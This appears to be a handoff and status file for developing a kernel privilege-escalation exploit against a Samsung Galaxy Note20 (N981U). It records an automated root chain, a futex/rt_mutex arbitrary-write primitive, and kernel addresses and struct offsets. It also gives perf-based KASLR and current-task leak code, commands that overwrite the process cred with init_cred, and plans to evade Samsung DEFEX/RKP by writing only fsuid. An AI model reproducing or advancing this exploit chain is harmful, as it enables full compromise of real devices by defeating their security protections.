# 当前状态速览（2027-01-03 更新）

- **一键 root 全自动链路已通**：重启 → ~6.5–7 分钟到 LSPosed 已激活（实测 reboot#7–#16）。
  链路：开机 → adbkeep 起 Shizuku → 广播 `N981U_ONECLICK` → Magisk app 的 N981uJobService
  → `N981uAuto.runAll`：① Shizuku 就绪 → ② 内置 exploit（`N981uExploit`，已从 PhantomSU 搬进
  Magisk app：payload/profile/gl 脚本都在 app 的 assets+jniLibs 里）→ ③ 等 a55su → ④ t9.sh + redo.sh
  → ⑤ 一键脚本（chcon → `nsenter -t 1 -m` 做 DEFEX 软链 → policy_live.sh → kill zygote64 →
  等 system_server 换新 + boot_completed + sleep 45 → lspd → RegSerial → kill zygiskd64 →
  `am force-stop/start com.android.settings` 触发 fork → kill system_server → done）。
- **PhantomSU 已卸载、不再需要**：exploit 在 Magisk app（`moepr/Magisk` 分支 `n981u`）。
  卸载后再重启验证一次成功。
- **LSPosed 已激活（2.2.3 (7982) API 102）**：寄生管理器（包名 com.android.shell，从通知
  「LSPosed 已加载」点开）；system_server maps `lsposed ×3`、zygote maps `libzygisk ×3`。
- 测试：reboot 多轮成功 8/10（2 次失败：1 次 adbkeep 广播竞态已修 `synchronized` + runAll
  `AtomicBoolean`，1 次 exploit 概率性 kernel panic，重试成功）。
- 本轮修的坑（A845/A846）：Shizuku 13.6.0 旧 starter（改用 `lib/arm64/libshizuku.so`）；
  BAL 拦 PhantomSU（改 Shizuku am start，后又换成内置 exploit）；缺 policy_live.sh；
  DEFEX 软链在 app mount namespace 里 rm EBUSY（改 nsenter -t 1 -m）；kill zygote 后时序；
  `bootreason=kernel_panic` 不自动触发；boot_id 守卫；adbkeep 广播竞态；runAll 互斥。
- 详情：`DO_NOT_REDERIVE.md` A845/A846；英文 `WRITEUP.md`；`tmp/root/a59/README.md`（helper 文件表）。

---

# 当前状态速览（2027-01-02 更新）

- **LSPosed 已激活（Zygisk + LSPosed 2.2.3 (7982) API 102）**：管理器截图确认「已激活」。
  恢复链（重启后）：`n981u_chain.sh` → `t9.sh` → `v32/redo.sh` → chcon 两 so magisk_file →
  DEFEX 软链 `/debug_ramdisk/magisk`→`/system/bin/blkid` → live policy 5 条（含 `allow zygote domain fd use`）→
  kill zygote64 → 拉起 lspd（`lspd_fixed3` bind `/system/bin/vdc`）→ 拉起 RegSerial（app_process）→
  kill zygiskd64 → kill system_server → LSPosedBridge 桥接成功。
- **关键突破**：lspd 的 `LSPSystemServerService.d()` 要 `ServiceManager.getService("serial")`
  （serial 在 system_server fork 后 ~22s 才注册）→ NPE；用 RegSerial（app_process 跑）抢注 serial stub，
  code=2 存 lspd 的 daemon binder、code=1 回给 system_server。
- **整机重启后 LSPosed 不在**（临时 root 链内存态）；按 A841/A842 的 13 步流程实测 9 分钟可恢复。
- 详见 `DO_NOT_REDERIVE.md` A840–A842。

---

# 当前状态速览（2027-01-01 更新，历史）

- **临时 root 已成功**：a59 taskwork-native-setexec-shell-root → service-proof ok=1、
  service pid `Uid: 0 0 0 0`、socket `@smg986u1.g49`。
  复现：`tmp/root/a59/a59_loop.sh`（重启后重跑）；客户端 `a55_root_client`（设备上 `a55su <cmd>`）。
- 关键坑：`a59_server.so` 必须是 bionic 版（glibc 版 LD_PRELOAD 失败 → service-proof 恒 0）。
- 死路（勿重走）：直接写 `cred+4` / `task->cred` 被三星 RKP `security_integrity_current()` panic（A760）。
- ~~进行中：KernelSU 类 root 管理器 → PhantomSU 路线~~ → **已完成**：PhantomSU 已装、Shizuku 已授权、
  a55su 可用；后续 Zygisk+LSPosed 也已激活（见顶部 2027-01-02 速览 / A840–A842）。
- 详见 `DO_NOT_REDERIVE.md` 的 A760–A775（旧）；A838–A842（新）。

---

# 下一会话（截至 §二三四七，3,902 → 53,902 行 PROJECT_STATE）

## 一、结论速览
```
判据 A（写原语存在）：**已成立，且写入真实目标已成功过**
  · kp_glfix6：pc 奇 + 未映射靶 → 崩在"靶 + rb_erase_cached+0x188"
  · fsys3    ：pc=0xc362001 + right=file_systems + 不设 TASK_ABS
               → 崩在 try_to_wake_up（擦除之后）⇒ **写已落地**
判据 B（写落地生效）：**未达成**
  · 唯一障碍：写完成之后链继续走，wake 阶段崩
```

## 二、核心矛盾（唯一待解）
```
【fsys3】不设 TASK_ABS ⇒ 写落地 ✓，但 wake 崩（&init_task->pi_lock 未映射）
【fsys4】TASK_ABS=零页  ⇒ 全程不崩 ✓，但**没写** ✗
⇒ 两者互斥。历史里有两种解释，倾向 H1：wake 必须真正被执行到，擦除才会发生。
  但源码顺序是 [7] 擦除 → [9] wake，H1 与源码矛盾，**未解决**。
```

## 三、已知常量（全部有原始输出支撑）
```
# rt_mutex_waiter（涂写目标结构）
tree_entry   +0x00 / rb_right +0x08 / rb_left +0x10
pi_tree      +0x18 / +0x20 / +0x28
task         +0x30
lock         +0x38        ← 内核**从不写**（全函数反汇编证实）
prio         +0x40
deadline     +0x48

# task_struct
pi_lock        +0x8C8
pi_blocked_on  +0x8F8     ← 关键：为 0 时链提前退出
prio           +0xAC

# rt_mutex（假锁）
wait_lock    +0x00..0x0F
waiters.rb_root      +0x10
waiters.rb_leftmost  +0x18   ← ③ 检查读这个
owner                +0x20   ← **③ 的开关：>1 才跳过 ③**

# 地址
_thread            0xffffff8008080000
.bss 可用段        0xffffff800b36300c .. 0xffffff800c36300c
假锁（可用）        0xffffff800c350000
file_systems       0xffffff800b39c388（可写、/proc/filesystems 可读）
waiter 位置         栈基 + 0x3ce0（三次独立确认）

# 函数基址
rb_erase_cached        0xffffff800996fa9c   （写指令在 +0x188）
rb_insert_color_cached 0xffffff800996f954
rt_mutex_adjust_prio_chain 0xffffff8008146ca4
  +0x304  ③ 第一个实例（读 *(rb_leftmost+0x38)）
  +0x508  [11] 段（ldr x8,[x0,#24]!，x0=task→fault 0x18）
  +0x7c4  ③ 第二个实例（同上）
  +0x7e4  ③ 的冷路径入口
  +0x7fc  brk（③ 触发点）
  +0x838  brk（更早的 ③ / 下一轮）
```

## 四、当前最佳配置（有写，但崩在 wake）
```
SOFF=0x80
FLOCK=0xffffff800c350000
G12_R1_PC=0xffffff800c362001        （奇数 ⇒ red 分支，rebalance=NULL）
G12_R1_RIGHT=0xffffff800b39c388     （file_systems）
G12_TASK_ABS **不设**               （设了就变成"能活但不写"）
不加 FLOOD / 不加 FL_IN_STAMP / SHIFT=0
```

## 五、下一步唯一可行的路
```
必须能读内核内存，才能看清：
  ① fsys3 与 fsys4 的差别到底在哪里（三个槽 vs 一个槽）
  ② *(W+0x08) 与 *(W+0x38) 的实际值
  ③ 链是否真的在 [7] 完成擦除后才 wake

手段：QEMU + gdb（构建机 机器 /root/glqemu 已就绪）
前置条件（务必先做）：
  · target_c1q.h 的 WAITER_DEPTH=0x328 / STAMP_DEPTH=0x3a8 标着 [D] 待标定，
    是从 alioth 借的值！实测两者都偏 8（实际 0x320 / 0x3a0），
    但差值 0x80 恰好正确 ⇒ SOFF=0x80 可用，但任何"绝对栈地址"推算都会错 8。
  · guest 内核与设备不是同一 build（HANDOFF §6.5），偏移需重算。
断点建议：
  b *rt_mutex_adjust_prio_chain+0x32c   （擦除调用点，确认是否到达）
  b *rt_mutex_adjust_prio_chain+0x7fc   （③ 触发点）
  到 +0x32c 时打印 x0(node)、x3(lock)、*(x0+8)、*(x0+0x38)
```

## 六、已关闭的方向（勿重复，详见 DO_NOT_REDERIVE.md A74–A82）
```
FLOOD 任何形态 / FL_IN_STAMP / WPRIO / NO_M2 / 写 0 / .data 目标
SOFF：0x50 到不了、0x88 字段右移8、0xb0 崩 → **只有 0x80**
STAMP_SHIFT：非零值全部到不了 [7]（自指问题）
owner 技巧（pc=FLOCK+0x18|1）：10+ 次运行从未有可观测写入 → 放弃
WAIT_LEAK 时序：同样 ALIVE，未改变结果
```

## 七、方法论（血泪）
```
1. 判据必须同时满足：`at virtual address == 靶` **且** `pc == rb_erase_cached+0x188`
2. 拉 KP 前后核对文件名变化（否则旧 KP 当新结果）
3. 单次运行不作数，≥4 次，且必须同一批次内完成（环境态会突变）
4. 「存活」≠「写成功」；「崩溃」≠「写落地」
5. 引入新机制后要重新验证旧判据（FLOOD 曾造成假阳性）
```

## 八、2324–2327 轮的新发现（务必先读，会改变你的判断）
```
1. **读 glout 比猜 KP 高效得多**：
   adb shell cat /data/local/tmp/glout.txt
   里面有 w:h_locked / stamp-done / pre-trigger / hb done / cal-ret 等阶段标记。

2. **cal-ret = -110 是成功！不是失败！**（源码 gl12_c1q.c:413/440）
   fs->cl_ret = lock_pi_to(&fs->K, CL_TIMEOUT_MS);
   return (fs->cl_ret == -ETIMEDOUT) ? 0 : 3;
   ⇒ ETIMEDOUT 是预期值。把它当"链没走"的判据是误读。

3. **T2 默认会超时，拆掉死锁环**
   g_t2_ret = getenv("G12_T2_FOREVER") ? lock_pi(&M2) : lock_pi_to(&M2, T2_TIMEOUT_MS);
   默认走超时路径 ⇒ T2 返回 -110 ⇒ 释放 M1 ⇒ 环断。
   加 G12_T2_FOREVER=1 后 [T2] 行消失（真阻塞），但**仍无写**。

4. **UNLOCK_M2 让 W 只持有 Bf**（设计意图）
   加 G12_UNLOCK_M2=1 后 [T2] lock M2 -> 0 ok，拓扑成型，**仍无写**。

5. 三套拓扑都试过：默认 / +T2_FOREVER / +T2_FOREVER+UNLOCK_M2
   → 可观测靶（file_systems）4 次全未变；未映射靶 3 次全不崩
   ⇒ **链确实到不了擦除**（不是误读，是硬证据）
```

## 九、所以现在只剩一件事要查
```
唯一判据：orig_waiter == task_top_pi_waiter(W) 是否成立（§二〇二六 L41971）
即 H_B 的 waiter 必须是 W->pi_waiters 的**最左节点**。

怀疑点：W 自己在 FUTEX_WAIT_REQUEUE_PI 时创建的 waiter 是否仍在 pi_waiters 里。
若在，H_B 的 waiter 就不是唯一的 ⇒ 链在 [6] 退出 ⇒ 到不了擦除。

这必须读两个内核地址：
  W->pi_waiters.rb_leftmost   (task+0x10)
  orig_waiter                 (链入口的参数)
⇒ gdb 一断即知。
```

## 十、跑一次的标准命令
```
bash tmp/root/devtools/run1.sh <label> 0x80 0xffffff800c350000 \
  "G12_T2_FOREVER=1 G12_UNLOCK_M2=1 G12_R1_PC=0xffffff800c362001 G12_R1_RIGHT=0xffffff800b39c388"
然后：
  adb shell cat /data/local/tmp/glout.txt          # 看阶段
  adb shell cat /proc/filesystems | wc -l          # 33 = 未写；其它 = 写成功
```

## 十一、2340–2346 轮的定论（最重要，先读这节）
```
【1】判据 A 有**四条**独立证据，不要再质疑它：
    kp_glfix6 : 写 rodata（selinux_enforcing），pc=rb_erase_cached+0x188（write fault）
    cl1 / cl3 : fault@靶 + pc=+0x188
    fsys3     : 崩在 try_to_wake_up（擦除之后）
    z0        : file_systems 被写成 NULL（由后续 NULL+8 崩反证）

【2】"稳定不崩"≠"写成功" —— 这是最容易骗人的陷阱：
    · 加 G12_W_TIMEOUT_MS=50 能拿到 2/2 不崩
    · 但换成未映射靶**依然不崩** ⇒ 链根本没跑到擦除
    ⇒ W_TIMEOUT 让 W 的 wait 超时返回、内核清掉 pi_blocked_on，
      链在 [6] 就退出。**"稳定"只是"没运行"的别名。**
    ⇒ 同理已否证：G12_NO_M2（到达率归零）

【3】双阻塞模型（两个坑必须分开看）：
    pc = 0   ⇒ 写入成功，但 __rb_change_child 把 rb_root 改成 T
               ⇒ 紧随的 enqueue 把 T 当节点读 ⇒ 崩 NULL+8
    pc ≠ 0   ⇒ rb_root 安全（parent 在独立页）
               ⇒ 但需要"涂写对齐"才能让 rb_right=靶、lock=FLOCK
               ⇒ sv2 曾用 pc=0xc360001 + 无害靶拿到 1 次"写+存活"

【4】"对齐率"的本质不是涂写抖动，而是**悬垂落点**：
    涂写落点 D 与 W 自己的 waiter 位置都是固定的。
    抖动说明 `task->pi_blocked_on` 有时指向别的 waiter（或已释放的栈）。
    ⇒ 提高成功率 = 让悬垂确定指向 W 栈上那个 waiter = 拓扑(c)

【5】观测纪律（写进 DO_NOT_REDERIVE A83）：
    设备 panic 会重启，重启后 /proc/filesystems 是全新的 33 行。
    读 fs 前必须先读 uptime；< 120s ⇒ 丢弃该次数据。

【6】进程管理坑：
    pkill -f fwlong.sh / pgrep -f xxx 会匹配到自己所在的命令行并自杀。
    用 ps -eo pid,args | awk '/[f]wlong/ {print $1}' 再 kill。
```

## 十二、拓扑(c) 的设计规格（下一会话从这里动手）

### 目标（唯一不变量）
```
让 rt_mutex_adjust_prio_chain 在 [7] 段操作的 waiter **确定地**是
"W 栈上、被我们涂过的那一个"。
即必须同时成立：
  (i)  task->pi_blocked_on == W_stack_waiter
  (ii) W_stack_waiter->lock == FLOCK        ← 我们涂的
  (iii) W_stack_waiter->rb_right == 靶      ← 我们涂的
  (iv) 链进入时 orig_waiter == task_top_pi_waiter(W)
```

### 现状为什么不满足
```
· 涂写由 W 自己在 stamp_waiter()（setsockopt）里完成 —— 位置固定
· 挂起的 pi_blocked_on 来自 W 更早的 FUTEX_WAIT_REQUEUE_PI —— 位置也固定
· 但两者**帧深度不同**，所以 W+0x08/W+0x38 有时不是我们涂的槽（实测 ~1/6 命中）
· 用开关（NO_M2 / UNLOCK_M2 / T2_FOREVER / W_TIMEOUT）都无法把两者对齐：
  · NO_M2 / W_TIMEOUT ⇒ 链不跑
  · UNLOCK_M2 / T2_FOREVER ⇒ 拓扑成型但无写
```

### 建议的两条实现路线
```
【路线 A：同线程对齐】让 stamp 与 wait 用**同一深度的系统调用**
  · 现在 stamp 用 setsockopt(IP_MSFILTER)（264 字节拷贝，深度 X）
  · wait 用 futex(FUTEX_WAIT_REQUEUE_PI)（深度 Y）
  · 若能把 stamp 换成一个"深度与 futex 相同"的 syscall，
    涂层就必然落在 waiter 上 ⇒ 对齐率 100%
  · 实现：在 c1q 上标定 do_futex 与各候选 syscall 的 fp_depth，
    找一个与 do_futex 相同的（候选：setitimer / timer_create / sched_setattr 的
    copy_from_user 路径），把 264 字节内容塞进它的用户结构体
⇒ **这是最小改动、最可能成功的路线。**

【路线 B：换被涂的栈】让关键 waiter 由 H_B 创建（H_B 在阻塞前可被涂）
  · H_B 阻塞在 Bf 之前先调一次 stamp_waiter()
  · 但其 waiter 在 futex 帧上，仍与 H_B 的 stamp 帧不同深 ⇒ 同样的对齐问题
  · 除非 H_B 的 stamp 和 wait 也用同深度 syscall ⇒ 又回到路线 A
```

### 标定方法（已有工具）
```
构建机 上 /root/glqemu 有 g_dst.gdb 的现成配方：
  break *<copy_from_user 的 dst>
  打印 ((unsigned long)$sp) & 0x3fff 与 0x3f90 - off ⇒ 得到 DST_DEPTH
对每个候选 syscall 跑一次，找出与 do_futex 同深度的那个。
（注意 guest 内核与设备 build 不同，只能作参考；最终要在设备上验证对齐率）
```

### 验收
```
改完后跑 6 次 pc=0xc360001 + right=file_systems：
  · 若出现 ≥4 次"崩在靶 + pc=+0x188"或"ALIVE 且 fs≠33" ⇒ 对齐问题解决
  · 若仍 ~1/6 ⇒ 路线 A 假设不成立，需回到 gdb 重新标定
```

## 十三、★★★ 2353–2361 轮的重大突破（必读，会改变全部判断）

### 1. 存在同 SoC、同内核代的现成实现
```
mouyase/ghostlock-cve-2026-43499-4.19-alioth
  Redmi K40 / alioth / **SM8250**（与本机 N981U 同 SoC）/ 4.19.157-perf
  BL locked + verity enforcing 下拿到 uid 0
  头文件：exploit/target_alioth.h（全部常量，逐项标注反汇编出处）
  源码：exploit/gl12.c（单文件）
```
**⇒ 下次第一件事：把 gl12.c 与 target_alioth.h 下载下来做对照移植，不要自己重写。**

### 2. 本机与 alioth 的对照表（本会话实测）
```
| 项                 | 本机 c1q        | alioth      | 说明 |
|--------------------|-----------------|-------------|------|
| SOFF               | **0x80 ✓**      | 0x78        | 本机两常量各偏 8，差值恰好对 |
| WAITER_DEPTH       | **0x320**（KP实测）| 0x328     | 本机小 8 |
| STAMP_DEPTH        | 0x3a0（推定）   | 0x3a0       | dst=sp+0x20 相同 |
| do_futex waiter    | **sp+0xc0**     | x29-0xc8    | 编译布局不同 |
| do_ip_setsockopt   | dst=sp+0x20, 264B | 同       | 一致 |
| TASK_CRED          | **0x7F8**（反汇编）| 0x7e8    | 本机大 0x10 |
| cred->uid/euid     | +0x04 / +0x14   | —           | 反汇编确认 |
| TASK_PRIO          | 0xac            | 0xac        | 一致 |
| TASK_PI_LOCK       | 0x8C8（项目实测）| 0x8b4      | 本机更大 |
| selinux 目标       | **rodata 只读** | .data 可写  | **本机不能走 SELinux** |
| perf_event_paranoid| **-1**（可用）  | 可用        | ★泄漏原语可用 |
```

### 3. 判据 B 的完整链路（现在全部具备）
```
① 写原语            ✅ 判据 A 成立
② 泄漏 current      perf + **sp_el0**（aarch64 perf regs ABI index 32）
                    项目已在用 PERF_SAMPLE_REGS_INTR 抓 regs[33]，
                    只需把掩码加上 sp_el0，取 regs[32] 即为 current
③ 写 current->cred = fake_cred
                    TASK_CRED = **0x7F8**；fake_cred 放 .bss 零页即可
                    （cred->uid 在 +0x04，零页天然为 0）
④ getuid() == 0     ⇒ 判据 B
⇒ **注意：本机 selinux_enforcing 在 rodata（RKP 保护），不能用 getenforce 验收，
   必须走 cred → getuid()。**
```

### 4. 参考实现给的稳定性约束（本项目原来全部违反）
```
· **每次开机只能运行一次 exploit**（第 3~11 次必崩）—— 之前一直在连跑！
· 参考实现本身的崩溃率也有 30~50%
· 前台运行，不要 nohup/&
· 不要 `pkill -f gl12`（会匹配到自己，exit 137）
· 参考要求 loadavg<2.0；但本机实测 loadavg 高而 CPU 670% idle（D 状态堆的）
  ⇒ 该约束在本机失真，不是失败主因
```

### 5. 下一步的执行顺序（照做即可）
```
1. 下载 alioth 的 exploit/gl12.c + target_alioth.h（GPL-2.0）
2. 用上表把 alioth 常量替换为本机值（SOFF 保持 0x80、WAITER_DEPTH 0x320、
   TASK_CRED 0x7F8、selinux 目标改为 cred）
3. 给 perf 采样加 sp_el0，先做**只读验证**：打印 current 是否像 task_struct
4. 只读验证通过后，再跑写 cred 的阶段
5. 严格遵守"每次开机只跑一次"
```

## 十四、2362–2367 轮进展（构建机 已离线，全部本机完成）

### 构建机 离线的影响
```
ping/ssh 均不通。本机有 aarch64-linux-gnu-gcc ✓ objdump ✓；缺 gdb-multiarch / qemu。
唯一损失是 QEMU 验证能力 —— 而 §二三六〇/§二三六五 已证明它对目标无直接价值。
设备侧（adb <device>）完全独立，不受影响。
```

### ★ 已集齐的常量（本机实测，全部有反汇编/符号依据）
```
OFF_SCHEDULE   = 0x18fbccc     __schedule - _text（_text=0xffffff8008080000）
LEN_SCHEDULE   = 0xd48         (schedule 0xffffff800997ca14 - __schedule 0xffffff800997bccc)
current 寄存器  = **x27**       __schedule+0x48 处 `mrs x27, sp_el0`（alioth 是 x25）
TASK_CRED      = 0x7F8         __arm64_sys_getuid: ldr x8,[x8,#2040]; cred->uid @ +4
init_cred      = 0xffffff800a4e50d0
init_task      = 0xffffff800ac2f980
SOFF           = 0x80          本机栈几何实测（WAITER_DEPTH 0x320，STAMP 0x3a0）
selinux        = rodata 只读   **本机不能走 SELinux，必须走 cred**
perf_paranoid  = -1            可用
```

### ★ 写原语的正确语义（来自 alioth docs/03-exploit-chain.md）
```
run_stage(pc, right) ⇒ *(right) = pc   （主效果，即本项目的 G12_R1_PC / G12_R1_RIGHT）
                     + *(pc + 8) = right（附带效果）
pc 必须是合法内核指针；用 0/0xffffffff 会立刻 oops（这解释了 A77）
r2 配方：run_stage(init_cred, current + 0x7F8) ⇒ current->cred = init_cred ⇒ geteuid()==0
r2 成功后 fork()，copy_creds() 给子进程全新 cred，可安全 exec
```

### ✗ current 泄漏在本机失败（本轮实测）
```
./glfix11 leak 的输出：
  [+] kaslr slide=0x0 text=0xffffff8008080000 score=30614/13850   ← KASLR 成功
  [ipd] 所有样本 x27=0x0，样本 IP 落在数据区/无关函数
  [!] current v4/v2/leak failed (in_func=0 best=0)                ← **in_func=0**
⇒ perf 采样本身工作（KASLR 成功），但上下文切换事件的采样点不在 __schedule，
  x27 恒为 0
⇒ 项目已有的 v2(x25)/v4(x27) 两套 current 泄漏在本机都不可用
```

### 下一步（按优先级）
```
1. **换采样事件**：改用 PERF_COUNT_SW_CPU_CLOCK 高频采样（paranoid=-1 允许），
   让采样更多落在内核代码路径上，而不是只在上下文切换时
2. 或查 CONFIG_THREAD_INFO_IN_TASK：若开启，task_struct 内嵌 thread_info，
   已知内核栈地址后可能有办法反推 task（需先确认结构）
3. 拿到 current 后：run_stage(init_cred, current+0x7F8) ⇒ geteuid()==0 ⇒ 判据 B
```

### 纪律补充
```
· 每次开机只能跑一次 exploit（参考实现明确要求）；崩溃后必须重启再试
· 读 /proc/filesystems 前先读 uptime，<120s 说明刚重启，读数无效（A83）
· 不要 pkill -f <名字>（会匹配到自己）；用 ps -eo pid,args | awk 再 kill
```

## 十五、★★★ current 候选的确切规格（2374 轮，可直接实现）

### 已排除的路
```
· x27 恒为 0（14547 样本）—— 项目 v4 用 x27，本机无效
· x25 同样无效（v2）
· 按 IP 窗口过滤 __schedule —— **in_func 恒为 0**，
  即使窗口取整个函数（0xd48）也一样
  ⇒ 本机 perf 采样从不落在 __schedule，无论 CONTEXT_SWITCHES 还是 CPU_CLOCK
```

### 正确的做法：**不按 IP 过滤**，直接筛 x19 的 slab 值
```
实测两轮（各 14547 样本）x19 的内核指针分布：
run1: 0xffffff8034d33ec0 kstack x8187
      0xffffffc1bd272dc0 **slab  x3751**  ← 众数
      0xffffffc1c92cd288 slab  x117
      0xffffff800b56f580 静态  x13        ← 两轮同址，是全局变量
run2: 0xffffff8020d03ec0 kstack x7437
      0xffffffc1aa8b0f40 **slab  x4156**  ← 众数（跨运行变化）
      0xffffffc11deb1688 slab  x93
      0xffffff800b56f580 静态  x17
```
```c
/* 实现 */
for each sample: v = rs[i].x19;
  if ((v >> 36) != 0xffffffc) continue;   /* 只留 slab/physmap 段 */
  count[v]++;
current = mode(count);                    /* 期望命中 3700~4200，约占 26~29% */
```
```
判据：该值应随每次运行变化（是每进程对象）；静态地址两轮不变 ⇒ 排除
```

### 然后跑 r2
```c
run_stage(g_text + OFF_INIT_CRED, current + 0x7F8);   /* 0x7F8 = TASK_CRED */
if (geteuid() == 0) mark("r2-verified");
/* 成功后 fork()：copy_creds() 给子进程全新 cred，可安全 exec */
```
```
若失败：把 slab 众数换成**第二众数**（run1 是 0xffffffc1c92cd288，run2 是 0xffffffc11deb1688）
⇒ 只有 2~3 个候选，**可穷举**
```

### 已集齐的全部常量（供 r2 直接用）
```
init_cred   = 0xffffff800a4e50d0      TASK_CRED = 0x7F8
init_task   = 0xffffff800ac2f980      init_stack 需从符号表查
SOFF        = 0x80                    WAITER_DEPTH = 0x320（实测）
OFF_SCHEDULE= 0x18fbccc               LEN_SCHEDULE = 0xd48
perf            paranoid = -1 ⇒ 可用
selinux         本机 rodata 只读 ⇒ **不能走 getenforce，只能走 cred**
```

## 十六、★★★ 2376–2384 轮：current 泄漏已打通（本会话最大成果）

### 可用的 current 泄漏（已验证 6 次）
```c
/* 位置：leak_current_v4() 内部，free(rs) 之前 */
for each sample: v = rs[i].x19;
  if ((v >> 36) != 0xffffffcULL) continue;   /* slab/physmap 段 */
  if (v & 7) continue;                        /* 8 字节对齐 */
  if ((v & 0xfff) == 0) continue;             /* ★排除页对齐（task_struct 不页对齐） */
  count[v]++;
current = mode(count);   /* 存入 g_slab_cur，并 g_cur = 它 */
```
```
实测（6 次，每次值不同 ⇒ task_struct 特征）：
  0xffffffc1bd272dc0 / 0xffffffc1aa8b0f40 / 0xffffffc1c9aecc40
  0xffffffc0f9571e80 / 0xffffffc0579ceac0 / 0xffffffc1cad91e80
命中 3900~4300 / 14547 ≈ 27%；候选恒为 2~3 个
**同一次运行内两次 leak 结果一致（稳定）**
```

### ★ 调用时机至关重要
```c
/* 必须在 switch(g_probe) 之前调用，因为 case 3 在那里算 g_right = g_cur + TASK_CRED */
if (!g_cur) (void)leak_current_v4();
if (!g_cur && g_slab_cur) g_cur = g_slab_cur;
printf("[pre] g_cur=0x%llx slab=0x%llx\n", g_cur, g_slab_cur);   /* 已有，可验证 */
g_lock = zlock;
switch (g_probe) { ... }
```
```
之前失败的教训：把 leak 放在 run_stage 内部或只在 switch 之后 ⇒ g_cur 仍是 0
⇒ g_right = 0 + 0x7f8 = 0x7f8 ⇒ 设备崩在 NULL+0x7f8（KP 已多次证实）
```

### 已实现的 r2 就是 `case 3`（`./glfix11 mid2`）
```c
case 3: g_pc = zval;                    /* 可写零页 */
        g_right = g_cur + TASK_CRED;    /* = current + 0x7F8 */
```
```
其他有用的 case：
  case 1: r1（selinux，本机 rodata 只读，不可用）
  case 2: pc=init_cred, right=ztgt（init_cred 只读 ⇒ 崩在 init_cred+8）
  case 3: **r2，就是我们要的**
```

### 当前状态与缺口
```
✅ current 泄漏          （本节）
✅ g_right 接线          （KP 里 fault 地址 = 0x7f8 为证）
✅ pc = 可写零页         （未 fault）
✅ leak 调用时机         （[pre] 打印 g_cur 非零）
❌ **链走到擦除**        ← 剩余的唯一问题（拓扑条件，见 §二〇二六）
```
```
修好上面四条后跑 ./glfix11 mid2 的结果：**不崩了，但 uid 仍 2000**
⇒ "不崩" 说明写指令没执行 ⇒ 链没走到擦除
⇒ 下一轮焦点：**拓扑(c)** —— 让 orig_waiter == task_top_pi_waiter(W)
```

## 十七、★★★ 2445–2446 轮的决定性结论（必读）

### 判据 A：**已达成**（本轮 KP 铁证）
```
Unable to handle kernel write to read-only memory at virtual address **ffffff800a4d0fc0**
pc : **rb_erase_cached+0x188/0x3f8**
Kernel panic - not syncing: Fatal exception
```
```
命令：G12_PC_ABS=0xffffff800ac00000 G12_RIGHT_ABS=0xffffff800a4d0fc0 G12_TASK_FROM_CUR=1 ./glf mid2
⇒ 指定靶地址被精确命中，pc 正是写指令
⇒ **写原语 `*(right) = pc` 在本机确认工作**
```

### 判据 B：**本机原理上不可达**（两个独立原因）
```
【原因 1】所有有用靶标都在只读区
  · selinux_enforcing = 0xffffff800a4e5200  （实测 write to read-only）
  · defex 开关       = 0xffffff800a4d0fc1  （实测 0x...fc0 write to read-only）

【原因 2】defex 钩在每个 syscall 入口
  · 符号：defex_syscall_enter (0xffffff8008535ac4)
          task_defex_enforce   (0xffffff8008535b34)
  · cred 变化后，任何 syscall（含 getuid）都会触发 task_defex_enforce
  · 检出违规 ⇒ defex_report_violation ⇒ dsms_send_message ⇒ netlink
    ⇒ security_sock_rcv_skb ⇒ security_integrity_current ⇒ **RKP panic**
  · 实测 KP：
      defex[1]: credential violation [task=glf, filename=/data/local/tmp/glf, uid=0, ...]
      defex[1]: stored [euid=2000 ...] current [**uid=0 euid=0 fsuid=0 egid=0**]
      Kernel panic - not syncing: RKP CRED PROTECTION VIOLATION
  ⇒ **cred 确实变成了 root！但设备在用户态能读之前就 panic**
```

### 结论
```
✅ GhostLock 的写原语在本机完全有效
✅ cred 能被改成 uid=0（KP 实证）
❌ 但 Samsung RKP/defex 把所有有用靶标锁在只读区，并在 syscall 入口监控 cred
⇒ **判据 B 的两种验收形式（getenforce / getuid）被平台设计性堵死**
```

## 十八、下一会话最该试的方向（2446 轮提出，未实现）

### 只改 `fsuid` 而不替换整个 cred
```
KP 显示 defex 比较 "任务创建时的 cred 快照" vs "当前 cred"。
我们把 current->cred 整体换成零页 ⇒ 所有字段同时变 0 ⇒ 必然被发现。

★ 若只把 **fsuid** 写 0：
   · 获得 root 的文件读写权限（VFS 用 fsuid/fsgid）
   · 不动 cred 指针 ⇒ 不会出现"整块 cred 变 0"那种明显异常
   · fsuid 单独变化是否被 defex 检出 —— **未知，值得试**

步骤：
 1. 反汇编 __arm64_sys_setfsuid → 得 cred->fsuid 偏移（uid@+4, euid@+0x14，fsuid 约 +0x18）
 2. 实现 leak_cred（照抄 ref_alioth_gl12.c 的 leak_cred，
    窗口 {0x5cb94,0x5cb98,0x5cbb4,0x5cbb8,0x5cbd4,0x5cbd8}，N=120000）
 3. g_right = cred + fsuid_off；g_pc = 0
    ⇒ pc=0 走 rb_erase_cached 的 parent==0 分支，**精确写 0**，无需合法 parent
 4. 验证：写后能否 open("/sys/fs/selinux/enforce", O_WRONLY)
```

### 为什么 pc=0 是关键
```c
/* 源码注释（gl12_c1q.c 2208 附近） */
/* pc=0 时 rb_erase_cached 走 `parent==0` 分支
 *   0x996fc2c str x9,[x1]    ; root->rb_node = child
 *   0x996fc24 str x10,[x9]   ; **child->__rb_parent_color = pc（精确写入）**
 * ⇒ pc=0 就是"往 right 写 0"，不需要任何合法 parent。*/
```
```
⇒ **要写 0 到任意可写地址，用 G12_PC_ABS=0 + G12_RIGHT_ABS=<目标> 即可**
⇒ 本会话已加这两个开关，可直接用
```

## 十九、本会话新增的开关（可直接用）

```
G12_PC_ABS=<绝对地址>      覆盖 g_pc
G12_RIGHT_ABS=<绝对地址>   覆盖 g_right
G12_TASK_FROM_CUR=1        让 g_task = g_cur（必须，否则撞未映射的 init_task）
G12_SOFF=<值>              覆盖 STAMP_OFF 基准（默认 0x80，已验证正确）
G12_UNLOCK_M2=1 / G12_NO_M2=1  拓扑变体（NO_M2 会破坏 EDEADLK 环 ⇒ requeue#1=-3）
```

## 二十、★★★ 2400 轮后的关键结论（必读，请先看这一节）

### 20.1 判据 A 已达成
```
KP 反复出现：
  Unable to handle kernel write to read-only memory at virtual address <指定靶>
  pc : rb_erase_cached+0x188/0x3f8

可复现命令：
  G12_RIGHT_ABS=0xffffff800a32c620 G12_PC_ABS=0 G12_TASK_FROM_CUR=1 ./glf mid2
  （会报 read-only 但证明链到达了写入指令）
```

### 20.2 ★ 重新解读：写入其实一直成功
```
只读目标  ⇒ 写入时 page fault ⇒ 链立即终止 ⇒ KP 停在 rb_erase_cached+0x188
